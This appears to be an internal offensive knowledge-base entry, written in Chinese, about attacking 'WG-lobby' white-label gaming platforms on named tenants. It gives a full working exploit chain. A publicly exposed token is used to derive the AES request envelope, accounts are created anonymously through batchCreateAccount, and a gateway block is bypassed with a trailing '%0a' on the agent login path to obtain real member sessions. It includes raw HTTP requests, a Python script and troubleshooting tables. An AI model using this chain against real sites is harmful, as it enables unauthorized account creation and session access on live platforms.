# WG-lobby 白标盘：9110 网关封户可经 /member/agent/login%0a 旁路（553 / 578 实弹）

## 0. 与同族条目的区别（先读，别重复劳动）

| kb 条目 | 租户 | 结论 | 与本条的关系 |
|---|---|---|---|
| kb 786 `wg-lobby-hall-agent-promote-batchcreateaccount-unauth-mass-a` | 132 / CNY | 匿名 batchCreateAccount 铸号成立；**会话不可得**（geetest4 后 1131） | 本条复用其建号原语 |
| kb 790 `wg-lobby-hall-batchcreateaccount-agent-login-nocaptcha-chain` | 658 / BRL、187 / INR | 铸号 + `agent/login` 免验证码直取会话；accountType=5/9 被降级为 2 | 本条是同一闭环，但**新增前提层**：租户处于 9110 网关封锁态 |
| kb 636 `wg-lobby-hall-api-trailing-lf-path-bypass-edge-post-rule` | 3316 | `%0a` 绕边缘 WAF 的 403 forbidden | 机制同源，但那条绕的是 **403 精确路径 WAF**，本条绕的是 **9110 Access Restricted 网关封户** |
| **本条** | **553 / IDR、578 / CNY** | **9110 封锁不覆盖 `member/agent/login%0a`**，被封租户仍可铸号并取会话 | - |

> 本条唯一新增的知识点是：**「member 命名空间被封（9110）」不构成硬边界**，
> 网关规则按精确路径匹配，`agent/login` 这条旁路仍是开的。
> 没有这一层的租户（如 658/187）直接用 kb 790 即可，不必看本条。

## 1. 前置条件

1. `/hall/api` 前缀可达（源站 IP 直连或同 IP 落地域）。
   本机有系统代理时：`requests.trust_env=False`、`curl --noproxy '*'`，
   否则代理页会造出假 200（该类目标第一大误判源）。
2. 站点头 `siteCode: <租户号>` + `currency: <该户启用币种>`。
   写错回 410099 / currency closed，别误判成已修复。
3. **公开 staticToken**：匿名 `GET /hall/api/gohal/getSysInfo?os_type=4` 的 `data.token`，
   平台级共享、前端 bundle 内联，**不是用户凭据**。
4. 无需注册 / 登录 / Cookie / 设备态 / 签名 / 人机验证。
5. python3 + requests + pycryptodome。

## 2. 判型：该租户是不是"9110 封户态"

这是本条能不能用的唯一分叉点，先打对照包。

```http
POST /hall/api/member/login%0a HTTP/1.1
Host: <TARGET>
siteCode: <SITE>
currency: <CUR>
token: <STATIC_TOKEN>
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad(
   {"username":"<任意账号>","userpass":"<口令>","osType":4,"clientType":5,
    "loginType":1,"loginId":"<uuid>","deviceHash":"<md5>"}
)))>
```

| 回显 | 含义 | 下一步 |
|---|---|---|
| `code=0, errorCode=41009110, msg="Access Restricted"` | **命中本条前提**：member 命名空间被网关封 | 走 §3 → §4 旁路 |
| `code=1124` + 一串 md5 | 普通 geetest4 前置层 | 不在本条范围，见 kb 655 |
| `code=1125` + `{"icon":...}` | icon 型极验 | 不在本条范围，见 kb 790 §3 |
| `code=1126` + `captchaId` + PoW 参数 | 九宫格 + PoW 注册/登录门 | 本条不适用（578 即此） |

## 3. 匿名铸号（account_type=2）

### 3.1 取公开 staticToken 并派生信封

```
GET /hall/api/gohal/getSysInfo?os_type=4      # 头：siteCode、currency
→ data.token = <STATIC_TOKEN>

k1 = md5(staticToken + md5hex(staticToken))[2:18]     # 16 字节
IV = b"5421698523412578"
body = base64( AES-128-CBC(k1, IV, zeroPad(json)) )
```

### 3.2 批量建号请求

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <TARGET>
siteCode: <SITE>
currency: <CUR>
token: <STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "accountType": 2,
  "list": [{"username":"<新账号>","password":"<口令>"}],
  "time": <epoch秒>
})))>
```

响应（200 / 216B，明文 JSON）：

```json
{"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"<新账号>","password":"<口令>"}],"failedList":null}}
```

`succeedList` 回传账号口令 = 已真实落库。

### 3.3 最小脚本

```python
import base64, hashlib, json, time, requests
from Crypto.Cipher import AES

HOST  = "https://<TARGET>"
SITE  = "553"
CUR   = "IDR"
STATIC = "<STATIC_TOKEN>"          # getSysInfo 的 data.token（平台级公开值）
IV    = b"5421698523412578"

s = requests.Session(); s.trust_env = False; s.verify = False

def k1(tok):
    return hashlib.md5((tok + hashlib.md5(tok.encode()).hexdigest()).encode()).hexdigest()[2:18].encode()

def enc(obj, key):
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * ((16 - len(raw) % 16) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

H = {"siteCode": SITE, "currency": CUR, "token": STATIC,
     "x-version": "9", "x-data-mode": "chipher", "Content-Type": "text/plain"}

print(s.post(f"{HOST}/hall/api/agent/promote/batchCreateAccount", headers=H, data=enc(
    {"accountType": 2, "list": [{"username": "zzqy073c", "password": "<口令>"}],
     "time": int(time.time())}, k1(STATIC))).text)
```

## 4. 关键一步：用 agent/login%0a 绕过 9110 取得会话

```http
POST /hall/api/member/agent/login%0a HTTP/1.1
Host: <TARGET>
data-is-agent-pc: 1
siteCode: <SITE>
currency: <CUR>
token: <STATIC_TOKEN>
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(k1, IV, zeroPad({
  "domain":"https://<TARGET>",
  "clientType":4,
  "loginType":1,
  "username":"<新账号>",
  "userpass":"<口令>",
  "loginId":"<uuid>",
  "deviceHash":"<md5>",
  "fromClub":3,
  "platformType":"1001",
  "pkgId":1,
  "osType":4,
  "version":8
})))>
```

成功回显（200 / 3244B）：

```json
{"code":1,"msg":"返回成功","data":{
  "session_key":"<39位>",
  "jwt_token":"<jwt>",
  "username":997419822,
  "account_type":2,
  "currency":"IDR"
}}
```

注意三点：
- **路径末尾必须有 `%0a`**（`/hall/api/member/agent/login%0a`），带 LF 才不撞网关规则。
- 头必须带 `data-is-agent-pc: 1`，否则可能落到会员侧逻辑（被 9110 或验证码门拦）。
- `username` 回显是平台内部 uid，不是自铸名；`platfromid` 字段才是自铸名。

## 5. 验证会话真实可用

会话态信封从 `k1` 换成 `kuid`，并补 `x-object-id`：

```http
POST /hall/api/gameCenter/gold HTTP/1.1
Host: <TARGET>
siteCode: <SITE>
currency: <CUR>
token: <SESSION_KEY>
x-object-id: {"uid":"<内部uid>"}
x-version: 9
x-data-mode: chipher
Content-Type: text/plain

<base64(AES-128-CBC(kuid, IV, zeroPad({})))>
# kuid = md5(session_key + uid)[:16]
```

期望 `200 / 216B`、`code=1` 且返回余额字段：

```json
{"game_gold":0,"bonus":"0","totalGold":"0","auditMode":1}
```

`POST /hall/api/active/tasks/index` → `200 / 512B code=1` 正常返回任务模板，进一步证明会话有效。

## 6. 判据表

| 现象 | 结论 |
|---|---|
| `member/login%0a` 回 `errorCode:41009110 Access Restricted` | 该租户处于网关封户态，**不是封死** |
| `batchCreateAccount` 200 + `code=1` + `succeedList` | 匿名铸号成立，账号已落库 |
| `member/agent/login%0a` 200 + `code=1` + `session_key` | **9110 封锁被绕过，拿到真实会员会话** |
| `member/agent/login%0a` 回 `1126` + `captchaId` | 该户没开 9110 而开了九宫格+PoW，本条不适用（578 即此） |
| 回 `41060 Packet analysis error` | 信封键选错（用了 kuid），换回 k1 |
| HTTP 403 + 13B "403 forbidden" | 边缘 WAF 精确路径规则，加 `x-version: 9` / 路径尾 `%0a`（见 kb 636） |
| 返回 HTML / SPA 外壳 | 命中代理页或 nginx 兜底，`--noproxy '*'` / `trust_env=False` |

## 7. 常见失败原因

1. **漏 `%0a`**：直接用 `/hall/api/member/agent/login` 会重新落回被网关规则覆盖的路径。
2. **漏 `data-is-agent-pc: 1`**：走到会员侧逻辑，回到 1124/9110。
3. **把 9110 当"整户封死"而放弃**：这是本条要纠正的历史误判；必须用 `agent/login%0a` 打一次对照。
4. **把 1126 当成 9110 的等价物**：1126 是九宫格+PoW 验证码门，绕不过去（578 即此），别硬套。
5. **信封键错**（kuid vs k1）→ 41060，被误读成权限拒绝。
6. **走系统代理** → 假 200。
7. **currency 与该租户不符** → 410099 / currency closed。

## 8. 影响边界（别夸大）

- **成立**：匿名批量铸真实会员账号（account_type=2，真落库）；
  **在处于 9110 封户态的租户上仍能取得真实会员会话**（session_key + jwt 可用）。
- **不成立**：资金动作。用 553 会话只读发奖面：`tasks/task` 三模板 `rules` 全为 null、
  `unreceiveAwardList` count=0、`gold` 全程 0/0/0 —— 未取得可领奖励或任何资金。
  account_type 恒为 2（Normal），代理后台读面为空（同 kb 790 结论）。
- **复现纪律**：每户只铸 1 个账号证明即可，不要往生产库批量塞数据；已产生的账号按流程处置。

## 9. 关联

- kb 786：同端点（132 户），只到建号原语。
- kb 790：同闭环（658/187），无 9110 前提层。
- kb 636：`%0a` 绕边缘 WAF 403 的同源机制。
- kb 788（temporaryAccountLogin 匿名铸 Temporary 会话）、kb 647/758（`member/register%0a` 注册链）、
  kb 655（geetest4 自动化）、kb 648（resetPassVerify 账号 oracle）——账号面替代路径。